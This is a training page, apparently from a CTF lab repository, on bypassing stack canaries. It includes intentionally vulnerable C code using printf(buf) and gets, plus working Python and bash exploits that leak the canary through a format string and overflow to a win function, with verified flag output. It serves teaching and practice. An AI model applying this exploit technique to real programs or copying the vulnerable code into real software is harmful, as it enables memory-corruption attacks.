# Stack canary bypass

> **Category:** PWN · Mitigations · **Difficulty:** Intermediate · **Owner:** P3 · **Lab demo:** `solves/s08_canary_bypass.py` (verified ✔, see [RESULTS.md](../../scripts/lab/RESULTS.md))
> **Related:** [Format string vulnerabilities](../format-string/README.md) · [ret2win (stack overflow to a win function)](../ret2win/README.md)
> **Practice first:** exercise P08 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview

- **What:** A random value (canary) sits before the saved return address; overwriting it aborts the program (`*** stack smashing detected ***`). Leak it, then write it back unchanged.
- **Objective:** Overflow past the canary without changing it.
- **Concepts:** Canary placement (rbp-8), lowest byte is 0x00, same canary for the whole process (and its forks).
- **Typical difficulty:** Intermediate.

## Recognition

- `checksec`: Canary found.
- Long input → `stack smashing detected`.
- A second bug that leaks memory (format string, over-read, uninitialised output).

## Prerequisites

- Layout: `[buffer][canary 8B][saved rbp 8B][return address]`.
- Canary's low byte is 0x00 (stops string leaks), the rest is random per process.
- Forking servers keep the same canary → byte-by-byte brute force.

## Tools

| Tool | When / why | Key command |
|---|---|---|
| checksec | Which protections are on | `checksec --file=./chall` |
| gdb + pwndbg/GEF | See registers/stack at the crash, check offsets | `gdb ./chall` → `cyclic 200` → `r` → `cyclic -l $rsp` |
| pwntools | Talk to the process/server, pack addresses, find gadgets | `from pwn import *; p64(addr); process('./chall')` |
| objdump / Ghidra | Read vuln(): buffer size, input call, win() | `objdump -d -M intel ./chall \| less` |

### Scripts and automation

- `challenges/pwn/scripts/pwn_triage.py ./chall` (protections, dangerous calls, win symbols, gadgets, suggested technique)
- `challenges/pwn/scripts/find_offset.py ./chall` (static) or `--cyclic` (crash + core file) (static mode also shows the buffer; canary is at rbp-8)
- Format-string leak loop from [Format string](../format-string/README.md)

## Solving workflow

1. Find the leak primitive (format string `%N$p`, `puts` over-read of a non-terminated buffer).
2. Identify the canary: 8 bytes ending in 00, random each run, located at rbp-8 in the leak.
3. Overflow: padding up to the canary, canary, 8 bytes for rbp, then your return target.
4. Combine with ret2win / ret2libc as needed.

**If that fails:**
- Over-read: overwrite the canary's 00 byte by 1 so `puts` prints it, then restore it.
- Forking server: brute force each canary byte (256 tries × 7).
- Overwrite something before the canary (variables, function pointers) instead.

## Worked example (verified in the local lab)

Canary enabled. The name is printed with `printf(buf)` (leak), then `gets(buf)` overflows.

Challenge files (`public/08/`): `08_canary_bypass.c`, `chall`, `common.h`, `flag.txt`

<!-- BEGIN lab-source src/08_canary_bypass.c -->
_Vulnerable code: `challenges/pwn/scripts/lab/src/08_canary_bypass.c`_

```c
#define WITH_FLAG_FUNCTION
#include "common.h"
/* Stack canary on: leak it with a format string, then overflow while keeping it intact. */
void win(void) { puts("Canary preserved."); print_flag(); exit(0); }

void vuln(void) {
    char buf[72];
    printf("Name: ");
    fgets(buf, sizeof buf, stdin);
    printf("Hi ");
    printf(buf);                       /* leak */
    printf("Now your message: ");
    gets(buf);                         /* overflow */
}

int main(void) { setup(); vuln(); puts("Bye."); return 0; }
```
<!-- END lab-source src/08_canary_bypass.c -->

<!-- BEGIN demo-code s08 -->
_File: `challenges/pwn/scripts/lab/solves/s08_canary_bypass.py`_

```python
"""08 Canary bypass: leak the canary with the format-string bug, then overflow and write it back unchanged."""
from common import start, chall, step, show, done, find_flag, protections
from pwn import p64, u64, ROP
import re
import subprocess

elf, path, _ = chall("08")
show("protections", protections(elf))
step("Layout from the disassembly of vuln(): canary at rbp-0x8, buffer address loaded before fgets")
asm = subprocess.run(["objdump", "-d", "-M", "intel", "--no-show-raw-insn", path], capture_output=True, text=True).stdout
vuln = asm.split("<vuln>:")[1].split("\n\n")[0]
canary_slot = int(re.search(r"mov +QWORD PTR \[rbp-(0x[0-9a-f]+)\],rax", vuln).group(1), 16)
buf = int(re.search(r"lea +rax,\[rbp-(0x[0-9a-f]+)\]", vuln).group(1), 16)
show("buffer at rbp-", hex(buf))
show("canary at rbp-", hex(canary_slot))
step("Find the printf argument index of the canary: leak %N$p and look for a word ending in 00")
_, io = start("08")
fmt = " ".join(f"%{i}$p" for i in range(6, 24)).encode()
io.sendlineafter(b"Name: ", fmt[:70])
words = io.recvuntil(b"message: ").split(b"Hi ")[1].split(b"Now")[0].split()
# the canary is a random 64-bit value whose lowest byte is 0x00 (and it is not a stack/libc/code address)
cands = [(i, int(w, 16)) for i, w in zip(range(6, 24), words) if w.startswith(b"0x")]
canary = next(v for i, v in cands if v & 0xff == 0 and v > 0xffffffffffff and (v >> 40) not in (0x7f, 0x7e, 0x55, 0x56))
idx = next(i for i, v in cands if v == canary)
show(f"canary (%{idx}$p)", hex(canary))
win = elf.symbols["win"]
ret = ROP(elf).find_gadget(["ret"])[0]
payload = b"A" * (buf - canary_slot) + p64(canary) + b"B" * 8 + p64(ret) + p64(win)
step("Overflow: padding to the canary, the canary itself, saved rbp, then ret + win")
io.sendline(payload)
out = io.recvall(timeout=3)
show("program output", out)
done(find_flag(out))
```
<!-- END demo-code s08 -->

Output of the verified run:

<!-- BEGIN demo-output s08 -->
```text
$ python3 solves/s08_canary_bypass.py
protections: arch=amd64 RELRO=Partial canary=True NX=True PIE=False
[*] Layout from the disassembly of vuln(): canary at rbp-0x8, buffer address loaded before fgets
    buffer at rbp-: 0x50
    canary at rbp-: 0x8
[*] Find the printf argument index of the canary: leak %N$p and look for a word ending in 00
    canary (%15$p): 0xac1e0975b02f3800
[*] Overflow: padding to the canary, the canary itself, saved rbp, then ret + win
    program output: b'Canary preserved.\nFLAG{leak_the_canary_keep_it_alive}\n\n'
[+] FLAG: FLAG{leak_the_canary_keep_it_alive}
```
<!-- END demo-output s08 -->

**Why it works:** the format string leak prints the canary; writing the same 8 bytes back at the right offset keeps `__stack_chk_fail` silent while the return address changes.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s08 -->
_File: `challenges/pwn/scripts/lab/solves/s08_canary_bypass.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 08 Canary bypass from a Kali terminal: leak the canary with %N$p in the same process (coprocess), overflow keeping it.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
cd ../public/08
checksec --file=./chall 2>&1 | grep -E 'RELRO|Stack|Canary|NX|PIE'
buf=$(objdump -d -M intel ./chall | awk '/<vuln>:/,/^$/' | grep -B5 'call.*fgets' | grep -o 'rbp-0x[0-9a-f]*' | head -1 | cut -d- -f2)
echo "[*] buffer at rbp-$buf, canary at rbp-0x8 -> $(( buf - 8 )) bytes of padding before the canary"
coproc P { ./chall; }
exec {IN}<&"${P[0]}" {OUT}>&"${P[1]}"        # keep the pipes even after the process exits
echo '%11$p %13$p %15$p %17$p %19$p' >&$OUT
read -t 5 -r line <&$IN; echo "    leak: $line"
canary=$(grep -o '0x[0-9a-f]*00\b' <<<"$line" | awk 'length($0) > 14' | head -1)
echo "[*] canary = $canary (random, lowest byte 00)"
win=$(nm ./chall | awk '$3=="win"{print "0x"$1}')
ret=$(ROPgadget --binary ./chall --only ret | awk '/: ret$/ && !f {print $1; f=1}')
python3 -c "import sys,struct; sys.stdout.buffer.write(b'A'*($buf-8) + struct.pack('<QQQQ', $canary, 0x4242424242424242, $ret, $win) + b'\n')" >&$OUT
timeout 3 cat <&$IN | tee /tmp/o08 || true
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o08 | head -1)"
```
<!-- END demo-kali s08 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s08 -->
```text
$ bash solves/s08_canary_bypass.sh
RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
[*] buffer at rbp-0x50, canary at rbp-0x8 -> 72 bytes of padding before the canary
    leak: Name: Hi 0x7f6fae2f7000 0x40128d 0xd0c1e776ea94de00 0x4014e1 0xd0c1e776ea94de00
[*] canary = 0xd0c1e776ea94de00 (random, lowest byte 00)
Now your message: Canary preserved.
FLAG{leak_the_canary_keep_it_alive}

[+] FLAG: FLAG{leak_the_canary_keep_it_alive}
```
<!-- END demo-kali-output s08 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends

- Counting the offset to the return address instead of to the canary.
- Leaking in one process and exploiting in another (canary changes per run).
- Confusing the canary with a libc/stack address.

### Advanced techniques and variations

- TLS canary overwrite (master canary in thread-local storage) in threaded binaries.
- Bypassing with arbitrary write to the GOT instead of the stack.

## Quick reference

| Clue / situation | First action |
|---|---|
| `stack smashing detected` | Find a leak first |
| Word ending in 00, random per run | That's the canary |
